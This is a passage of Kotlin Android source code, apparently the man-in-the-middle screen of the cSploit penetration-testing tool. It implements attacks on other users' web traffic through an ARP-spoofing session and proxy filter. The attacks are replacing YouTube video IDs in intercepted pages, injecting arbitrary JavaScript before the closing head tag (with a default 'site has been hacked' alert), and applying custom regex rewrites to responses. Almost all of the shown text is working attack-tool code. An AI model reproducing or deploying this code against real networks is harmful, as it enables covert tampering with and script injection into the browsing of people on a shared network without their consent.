                                            val videoId: String? =
                                                matcher.group(1)

                                            mSpoofSession = SpoofSession()
                                            try {
                                                mSpoofSession!!.start(
                                                    object :
                                                        OnSessionReadyListener {
                                                        override fun onSessionReady() {
                                                            System.getProxy()!!
                                                                .setFilter(
                                                                    object :
                                                                        ProxyFilter {
                                                                        override fun onDataReceived(
                                                                            headers: String?,
                                                                            data: String?
                                                                        ): String? {
                                                                            var data =
                                                                                data
                                                                            if (data!!.matches(
                                                                                    Regex(
                                                                                        "(?s).+/v=[a-zA-Z0-9_-]+.+"
                                                                                    )
                                                                                )
                                                                            )
                                                                                data =
                                                                                    data.replace(
                                                                                        Regex(
                                                                                            "(?s)/v=[a-zA-Z0-9_-]+"
                                                                                        ),
                                                                                        "/v=" + videoId
                                                                                    )
                                                                            else if (data.matches(
                                                                                    Regex(
                                                                                        "(?s).+/v/[a-zA-Z0-9_-]+.+"
                                                                                    )
                                                                                )
                                                                            )
                                                                                data =
                                                                                    data.replace(
                                                                                        Regex(
                                                                                            "(?s)/v/[a-zA-Z0-9_-]+"
                                                                                        ),
                                                                                        "/v/" + videoId
                                                                                    )
                                                                            else if (data.matches(
                                                                                    Regex(
                                                                                        "(?s).+/embed/[a-zA-Z0-9_-]+.+"
                                                                                    )
                                                                                )
                                                                            )
                                                                                data =
                                                                                    data.replace(
                                                                                        Regex(
                                                                                            "(?s)/embed/[a-zA-Z0-9_-]+"
                                                                                        ),
                                                                                        "/embed/" + videoId
                                                                                    )

                                                                            return data
                                                                        }
                                                                    }
                                                                )
                                                        }

                                                        override fun onError(
                                                            error: String?,
                                                            resId: Int
                                                        ) {
                                                            var error = error
                                                            error = if (
                                                                error == null
                                                            ) getString(resId)
                                                            else error
                                                            setSpoofErrorState(
                                                                error
                                                            )
                                                        }
                                                    }
                                                )

                                                activity.setVisibility(
                                                    View.VISIBLE
                                                )

                                                Toast.makeText(
                                                    this@MITM,
                                                    getString(R.string.tap_again),
                                                    Toast.LENGTH_LONG
                                                ).show()
                                            } catch (
                                                e: ChildManager.ChildNotStartedException
                                            ) {
                                                System.errorLogging(e)
                                                Toast.makeText(
                                                    this@MITM,
                                                    getString(
                                                        R.string.child_not_started
                                                    ),
                                                    Toast.LENGTH_LONG
                                                ).show()
                                            }
                                        } else
                                            ErrorDialog(
                                                getString(R.string.error),
                                                getString(
                                                    R.string.error_video_url
                                                ), this@MITM
                                            ).show()
                                    }
                                }
                            ).show()
                        } else
                            setStoppedState()
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_script_injection),
                getString(R.string.mitm_script_injection_desc),
                R.drawable.ic_hex_mitm_injection,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        val activity =
                            v.findViewById<ProgressBar>(R.id.itemActivity)

                        if (activity.getVisibility() == View.INVISIBLE) {
                            setStoppedState()

                            ChoiceDialog(
                                this@MITM, getString(R.string.choose_method),
                                arrayOf(
                                    getString(R.string.local_files),
                                    getString(R.string.custom_code)
                                ),
                                object : ChoiceDialogListener {
                                    override fun onChoice(choice: Int) {
                                        if (choice == 0) {
                                            try {
                                                mCurrentActivity = activity
                                                startActivityForResult(
                                                    mScriptPicker!!, SELECT_SCRIPT
                                                )
                                            } catch (
                                                e: ActivityNotFoundException
                                            ) {
                                                ErrorDialog(
                                                    getString(R.string.error),
                                                    getString(
                                                        R.string.error_file_intent
                                                    ), this@MITM
                                                ).show()
                                            }
                                        } else {
                                            InputDialog(
                                                "Javascript",
                                                getString(
                                                    R.string.enter_js_code
                                                ),
                                                "<script type=\"text/javascript\">\n" +
                                                    "  alert('This site has been hacked with cSploit!');\n" +
                                                    "</script>",
                                                true,
                                                false,
                                                this@MITM,
                                                object : InputDialogListener {
                                                    override fun onInputEntered(
                                                        input: String
                                                    ) {
                                                        val js = input.trim()
                                                        if (!js.isEmpty() ||
                                                            !js.startsWith(
                                                                "<script"
                                                            )
                                                        ) {
                                                            mSpoofSession =
                                                                SpoofSession()
                                                            try {
                                                                mSpoofSession!!
                                                                    .start(
                                                                        object :
                                                                            OnSessionReadyListener {
                                                                            override fun onSessionReady() {
                                                                                System.getProxy()!!
                                                                                    .setFilter(
                                                                                        object :
                                                                                            ProxyFilter {
                                                                                            override fun onDataReceived(
                                                                                                headers: String?,
                                                                                                data: String?
                                                                                            ): String? {
                                                                                                return data!!.replace(
                                                                                                    Regex(
                                                                                                        "(?i)</head>"
                                                                                                    ),
                                                                                                    js + "</head>"
                                                                                                )
                                                                                            }
                                                                                        }
                                                                                    )
                                                                            }

                                                                            override fun onError(
                                                                                error: String?,
                                                                                resId: Int
                                                                            ) {
                                                                                var error =
                                                                                    error
                                                                                error =
                                                                                    if (error == null)
                                                                                        getString(
                                                                                            resId
                                                                                        )
                                                                                    else
                                                                                        error
                                                                                setSpoofErrorState(
                                                                                    error
                                                                                )
                                                                            }
                                                                        }
                                                                    )

                                                                activity.setVisibility(
                                                                    View.VISIBLE
                                                                )

                                                                Toast.makeText(
                                                                    this@MITM,
                                                                    getString(
                                                                        R.string.tap_again
                                                                    ),
                                                                    Toast.LENGTH_LONG
                                                                ).show()
                                                            } catch (
                                                                e: ChildManager.ChildNotStartedException
                                                            ) {
                                                                System.errorLogging(
                                                                    e
                                                                )
                                                                Toast.makeText(
                                                                    this@MITM,
                                                                    getString(
                                                                        R.string.child_not_started
                                                                    ),
                                                                    Toast.LENGTH_LONG
                                                                ).show()
                                                            }
                                                        } else
                                                            ErrorDialog(
                                                                getString(
                                                                    R.string.error
                                                                ),
                                                                getString(
                                                                    R.string.error_js_code
                                                                ), this@MITM
                                                            ).show()
                                                    }
                                                }
                                            ).show()
                                        }
                                    }
                                }
                            ).show()
                        } else {
                            mCurrentActivity = null
                            setStoppedState()
                        }
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_custom),
                getString(R.string.mitm_custom_desc),
                R.drawable.ic_hex_mitm_custom,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        val activity =
                            v.findViewById<ProgressBar>(R.id.itemActivity)

                        if (activity.getVisibility() == View.INVISIBLE) {
                            setStoppedState()

                            CustomFilterDialog(
                                getString(R.string.custom_filter), this@MITM,
                                object : CustomFilterDialogListener {
                                    override fun onInputEntered(
                                        from: ArrayList<String>,
                                        to: ArrayList<String>
                                    ) {
                                        if (!from.isEmpty() && !to.isEmpty()) {
                                            try {
                                                for (exp in from) {
                                                    Pattern.compile(exp)
                                                }

                                                mSpoofSession = SpoofSession()
                                                mSpoofSession!!.start(
                                                    object :
                                                        OnSessionReadyListener {
                                                        override fun onSessionReady() {
                                                            System.getProxy()!!
                                                                .setFilter(
                                                                    object :
                                                                        ProxyFilter {
                                                                        override fun onDataReceived(
                                                                            headers: String?,
                                                                            data: String?
                                                                        ): String? {
                                                                            var data =
                                                                                data
                                                                            for (i in 0 until from.size) {
                                                                                data =
                                                                                    data!!.replace(
                                                                                        Regex(
                                                                                            from.get(
                                                                                                i
                                                                                            )
                                                                                        ),
                                                                                        to.get(i)
                                                                                    )
                                                                            }

                                                                            return data
                                                                        }
                                                                    }
                                                                )
                                                        }

                                                        override fun onError(
                                                            error: String?,
                                                            resId: Int
                                                        ) {
                                                            var error = error
                                                            error = if (
                                                                error == null
                                                            ) getString(resId)
                                                            else error
                                                            setSpoofErrorState(
                                                                error
                                                            )
                                                        }
                                                    }
                                                )

                                                activity.setVisibility(
                                                    View.VISIBLE
                                                )

                                                Toast.makeText(
                                                    this@MITM,
                                                    getString(R.string.tap_again),
                                                    Toast.LENGTH_LONG
                                                ).show()
                                            } catch (e: PatternSyntaxException) {
                                                ErrorDialog(
                                                    getString(R.string.error),
                                                    getString(
                                                        R.string.error_filter
                                                    ) + ": " +
                                                        e.getDescription() +
                                                        " .", this@MITM
                                                ).show()
                                            } catch (
                                                e: ChildManager.ChildNotStartedException
                                            ) {
                                                System.errorLogging(e)
                                                Toast.makeText(
                                                    this@MITM,
                                                    getString(
                                                        R.string.child_not_started
                                                    ),
                                                    Toast.LENGTH_LONG
                                                ).show()
                                            }
                                        } else
                                            ErrorDialog(
                                                getString(R.string.error),
                                                getString(R.string.error_filter),
                                                this@MITM
                                            ).show()
                                    }
                                }
                            ).show()
                        } else
                            setStoppedState()
                    }
                }, null
            )
        )
        refreshSessionHeader()
        if (mLog != null) {
            val target: Target? = System.getCurrentTarget()
            mLog!!.log(
                "Listo. Objetivo: " +
                    (if (target == null) "sin objetivo" else target.toString()) +
                    " · " + mActions.size + " acciones."
            )
        }
    }

    protected override fun onResume() {
        super.onResume()
        refreshSessionHeader()
        if (mActionAdapter != null)
            mActionAdapter!!.notifyDataSetChanged()
    }

    @Deprecated("Deprecated in Java")
    override fun onBackPressed() {
        setStoppedState()
        super.onBackPressed()
        overridePendingTransition(R.anim.fadeout, R.anim.fadein)
    }

    companion object {
        private const val SELECT_PICTURE: Int = 1010
        private const val SELECT_SCRIPT: Int = 1011
        private val YOUTUBE_PATTERN: Pattern = Pattern.compile(
            "youtube\\.com/.*\\?v=([a-z0-9_-]+)", Pattern.CASE_INSENSITIVE
        )
    }
}
